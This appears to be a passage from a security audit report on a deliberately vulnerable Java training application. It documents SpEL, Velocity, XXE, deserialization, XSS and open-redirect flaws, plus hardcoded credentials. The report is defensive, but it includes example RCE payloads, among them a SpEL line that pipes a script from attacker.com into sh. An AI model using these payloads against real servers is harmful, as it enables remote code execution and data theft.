- **Explanation**: The application takes the user-supplied `template` parameter directly from the HTTP request and passes it to `Velocity.evaluate()`. This method parses and executes the string as a Velocity template. An attacker can inject malicious template code (e.g., `#set($e="e");$e.getClass().forName("java.lang.Runtime")...`) to access Java classes and execute arbitrary system commands on the server, resulting in full Remote Code Execution (RCE).

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection via Unrestricted Evaluation Context

- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The user-supplied `value` parameter is passed directly into `SpelExpressionParser.parseExpression()` and evaluated with the default `StandardEvaluationContext` (implicit when no context is provided). This context allows access to all Java types and methods. An attacker can achieve **Remote Code Execution** by supplying a payload such as:
  ```
  T(java.lang.Runtime).getRuntime().exec("touch /tmp/pwned")
  ```
  or exfiltrate data, read files, or perform any action available to the JVM process.

---

### [CRITICAL] SpEL Injection via Template Parsing with StandardEvaluationContext

- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: Although a `TemplateParserContext` is used (requiring `#{...}` delimiters), the expression is evaluated with a `StandardEvaluationContext`, which grants full access to Java types. An attacker can inject arbitrary code using the template syntax:
  ```
  #{T(java.lang.Runtime).getRuntime().exec('curl attacker.com/shell.sh | sh')}
  ```
  This results in **Remote Code Execution** on the server. The template context provides no security benefit when paired with an unrestricted evaluation context.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via Spring `redirect:` prefix

- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name without any validation. An attacker can supply an arbitrary external URL (e.g., `?url=https://evil.com`) and the server will issue a redirect to that site. This can be used in phishing attacks to lend credibility (the link originates from a trusted domain) or to steal credentials on a spoofed login page.

---

### [HIGH] Open Redirect via `response.setHeader("Location", ...)`

- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```java
@RequestMapping("/setHeader")
@ResponseBody
public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
    String url = request.getParameter("url");
    response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
    response.setHeader("Location", url);
}
```
- **Explanation**: The user-supplied `url` parameter is set directly as the `Location` header with no validation or whitelist check. An attacker can craft a link to this endpoint with an arbitrary external URL, causing a 301 redirect to a malicious site. The 301 status makes this especially dangerous because browsers will cache the redirect permanently.

---

### [HIGH] Open Redirect via `response.sendRedirect()`

- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```java
@RequestMapping("/sendRedirect")
@ResponseBody
public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
    String url = request.getParameter("url");
    response.sendRedirect(url); // 302 redirect
}
```
- **Explanation**: The `url` parameter is passed directly to `response.sendRedirect()` without any validation. An attacker can redirect users to an arbitrary external site. This is a classic open redirect that can be leveraged for phishing, token theft, or bypassing security controls that trust the domain.

---

### [MEDIUM] Path Traversal via `request.getRequestDispatcher()`

- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-22
- **Evidence**:
```java
@RequestMapping("/forward")
@ResponseBody
public static void forward(HttpServletRequest request, HttpServletResponse response) {
    String url = request.getParameter("url");
    RequestDispatcher rd = request.getRequestDispatcher(url);
    try {
        rd.forward(request, response);
    } catch (Exception e) {
        e.printStackTrace();
    }
}
```
- **Explanation**: The user-supplied `url` parameter is passed directly to `request.getRequestDispatcher()` without sanitization. An attacker can use path traversal sequences (e.g., `?url=/WEB-INF/web.xml` or `?url=../admin/secret`) to forward the request to internal application resources that should not be accessible. This can lead to information disclosure of sensitive configuration files or access to protected internal endpoints, bypassing access controls.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `reflect` method takes the `xss` request parameter and returns it directly in the HTTP response body without any sanitization or output encoding. An attacker can craft a URL with a malicious JavaScript payload (e.g., `?xss=<script>...</script>`) which will be executed in the victim's browser.

### [HIGH] Stored Cross-Site Scripting (XSS) via Cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:42`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
```
- **Explanation**: The `store` method accepts user input and stores it directly into a cookie without validation or encoding. While this sets the cookie, the vulnerability is fully realized in the `show` method (line 57) which reads this cookie and returns it to the browser unsanitized, allowing an attacker to store a persistent XSS payload that executes for any user visiting the `/stored/show` endpoint.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Remote Code Execution via Unsafe XStream Deserialization

- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28-29`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The `/xstream` endpoint reads the raw HTTP request body and deserializes it using XStream after explicitly granting `AnyTypePermission.ANY`, which disables all type restrictions. An attacker can send a crafted XML payload that instantiates arbitrary Java classes (e.g., `ProcessBuilder`, `java.lang.Runtime`, or known gadget-chain classes from the classpath) to achieve **Remote Code Execution** on the server. Because `AnyTypePermission.ANY` is used, even patched versions of XStream (≥ 1.4.7) that normally enforce a default security framework are rendered insecure. The attacker only needs to set `Content-Type: application/xml` and supply a malicious serialized object graph in the request body.

## src/main/java/org/joychou/controller/XXE.java

### [CRITICAL] XML External Entity (XXE) Injection via XMLReader

- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The `XMLReader` is created and used to parse user-supplied XML without disabling external entity processing. An attacker can supply a crafted XML payload with a DTD containing external entity references to read local files (e.g., `/etc/passwd`), perform SSRF, or cause Denial of Service.

---

### [CRITICAL] XML External Entity (XXE) Injection via SAXBuilder (JDOM2)

- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The JDOM2 `SAXBuilder` is instantiated with default settings, which allow external entity resolution. An attacker can exploit this to read arbitrary files from the server or perform SSRF by sending a malicious XML document.

---

### [CRITICAL] XML External Entity (XXE) Injection via SAXReader (dom4j)

- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The dom4j `SAXReader` is used without disabling DTDs or external entities. An attacker can inject XML with external entity declarations to exfiltrate data from the server.

---

### [CRITICAL] XML External Entity (XXE) Injection via SAXParser

- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The `SAXParserFactory` is created with default settings. Without explicitly disabling external entities, the parser is vulnerable to XXE attacks allowing file disclosure and SSRF.

---

### [CRITICAL] XML External Entity (XXE) Injection via Apache Commons Digester

- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The Apache Commons Digester parses user input without disabling external entities. This allows an attacker to perform XXE attacks to read sensitive files or interact with internal services.

---

### [CRITICAL] XML External Entity (XXE) Injection via DocumentBuilder with Data Exfiltration

- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml

// 遍历xml节点name和value
StringBuilder buf = new StringBuilder();
NodeList rootNodeList = document.getChildNodes();
for (int i = 0; i < rootNodeList.getLength(); i++) {
    Node rootNode = rootNodeList.item(i);
    NodeList child = rootNode.getChildNodes();
    for (int j = 0; j < child.getLength(); j++) {
        Node node = child.item(j);
        buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
    }
}
return buf.toString();
```
- **Explanation**: The `DocumentBuilderFactory` is used with default settings (external entities enabled). Crucially, the parsed content (including resolved entity values) is returned directly to the user in the HTTP response, making this a highly exploitable in-band XXE vulnerability for data exfiltration.

---

### [CRITICAL] XML External Entity (XXE) Injection via DocumentBuilder with XInclude

- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is explicitly enabled without disabling external entities. An attacker can use XInclude directives (e.g., `<xi:include href="file:///etc/passwd"/>`) to include arbitrary files from the server, which are then processed and potentially returned in the response.

---

### [CRITICAL] XML External Entity (XXE) Injection via XMLReader from SAXParserFactory

- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: An `XMLReader` obtained from a default `SAXParserFactory` is used to parse user input. The factory and reader have no protections against external entities, allowing XXE attacks.

---

### [CRITICAL] XML External Entity (XXE) Injection via DocumentHelper (dom4j)

- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: The `DocumentHelper.parseText()` method from dom4j (versions prior to 2.1.1) parses XML with external entity processing enabled by default. An attacker can exploit this to read server files or perform SSRF.

---

### [HIGH] XML External Entity (XXE) Injection via XMLBeam (CVE-2018-1259)

- **File**: `src/main/java/org/joychou/controller/XXE.java:420`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
    }catch (Exception e){
        e.printStackTrace();
        return ResponseEntity.ok("error");
    }
}
```
- **Explanation**: Spring's `@RequestBody` with the `@ProjectedPayload` / `@XBRead` (XMLBeam) annotation processes XML input. In vulnerable versions of xmlbeam, this allows XXE attacks when the content type is set to XML. An attacker can send a crafted XML body to read files or perform SSRF. The resolved data is reflected in the response via `user.getUserName()`.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [CRITICAL] XML External Entity (XXE) Injection via OOXML File Upload

- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The application accepts a user-uploaded `.xlsx` (OOXML) file and parses it using `XSSFWorkbook` from Apache POI. OOXML files are ZIP archives containing XML documents. If the `poi-ooxml` dependency is version 3.10 or below (as noted in the code comments), the underlying XML parser does not disable external entity resolution by default. An attacker can craft a malicious `.xlsx` file containing an XXE payload in one of its internal XML parts (e.g., `[Content_Types].xml`). When the server parses the file, it will resolve the external entity, allowing the attacker to:

1. **Read arbitrary files** from the server (e.g., `/etc/passwd`, application config files, private keys) by referencing them via `SYSTEM` entities.
2. **Perform Server-Side Request Forgery (SSRF)** by using `http://` or `ftp://` URIs in the entity definition to probe internal networks.
3. **Cause a Denial of Service** via the "Billion Laughs" entity expansion attack or by referencing large/unreachable resources.

The exfiltrated data is returned to the attacker because the parsed cell values are appended to `sbResult` and returned as the HTTP response body (line 73), making this a **direct/in-band XXE** with full data exfiltration capability.

**Remediation**: Upgrade `poi-ooxml` to version 3.15 or above, which enables secure XML parsing defaults. Additionally, consider validating uploaded file types and content before processing.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via xlsx-streamer library processing untrusted file upload

- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The application accepts a user-uploaded file (an `.xlsx` file) and parses it using the `xlsx-streamer` library (`StreamingReader.builder().open(...)`) without any version check or XML hardening. A vulnerable version of `xlsx-streamer` (below 2.1.0) does not disable external entity resolution when parsing the internal XML files of the XLSX archive (such as `xl/workbook.xml`). An attacker can craft a malicious `.xlsx` file containing an XXE payload in its internal XML structure. When the server processes this file, the XML parser will resolve external entities, allowing the attacker to perform Server-Side Request Forgery (SSRF), read sensitive files from the server's filesystem (e.g., `/etc/passwd`), or potentially cause a Denial of Service.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [CRITICAL] Hardcoded Credentials in Source Code

- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
    auth
            .inMemoryAuthentication()
            .withUser("joychou").password("joychou123").roles("USER").and()
            .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Usernames and passwords are hardcoded directly in the source code. Anyone with access to the repository (or anyone who can decompile the deployed artifact) can extract these credentials. The `admin` account has `ADMIN` role, granting full administrative access. These credentials cannot be rotated without a code change and redeployment.

---

### [HIGH] Plaintext Password Storage Without Password Encoder

- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-256
- **Evidence**:
```java
    auth
            .inMemoryAuthentication()
            .withUser("joychou").password("joychou123").roles("USER").and()
            .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: No `PasswordEncoder` bean is configured. Spring Security will either fail to start or fall back to plaintext comparison. Passwords are stored and compared in cleartext, meaning any memory dump, log exposure, or configuration leak reveals the actual passwords. A `BCryptPasswordEncoder` (or similar) should be used.

---

### [MEDIUM] CSRF Protection Disabled by Default

- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:32`
- **CWE**: CWE-352
- **Evidence**:
```java
    @Value("${joychou.security.csrf.enabled}")
    private Boolean csrfEnabled = false;
```
- **Explanation**: The `csrfEnabled` field defaults to `false`. If the property `joychou.security.csrf.enabled` is missing from the configuration, the `@Value` injection may fail or the field retains its default, leaving CSRF protection disabled. All state-changing requests (POST, PUT, DELETE, etc.) become vulnerable to Cross-Site Request Forgery attacks.

---

### [MEDIUM] CORS Origin Misconfiguration — Missing Scheme

- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-346
- **Evidence**:
```java
    allowOrigins.add("joychou.org");
    allowOrigins.add("https://test.joychou.me");
```
- **Explanation**: The origin `"joychou.org"` is missing the scheme (`http://` or `https://`). The `Origin` header sent by browsers always includes the scheme (e.g., `https://joychou.org`). This entry will never match a real browser request, silently breaking intended CORS functionality. If a developer later "fixes" this by using `setAllowedOriginPatterns("*")` or a wildcard to compensate, it could introduce a far more dangerous CORS misconfiguration allowing any origin with credentials.

## src/main/resources/logback-online.xml

### [MEDIUM] JMX Configurator Exposes Logback Configuration Remotely

- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-16 (Configuration)
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element registers the Logback configuration through JMX, allowing anyone with access to the JMX interface to dynamically modify logging configuration at runtime. An attacker with JMX access (e.g., via a network-exposed JMX port or a compromised monitoring tool) could:

1. **Redirect logs to a remote attacker-controlled server** by changing appender configuration, leading to information disclosure of sensitive data (credentials, tokens, PII) being logged.
2. **Enable DEBUG/TRACE level logging** on security-sensitive packages to exfiltrate secrets, internal state, or credentials that are normally suppressed at INFO level.
3. **Add a new appender** that writes log data to an attacker-controlled destination.

If the JMX port is inadvertently exposed on the network (common in containerized or cloud deployments), this becomes remotely exploitable without authentication when JMX security is not configured.
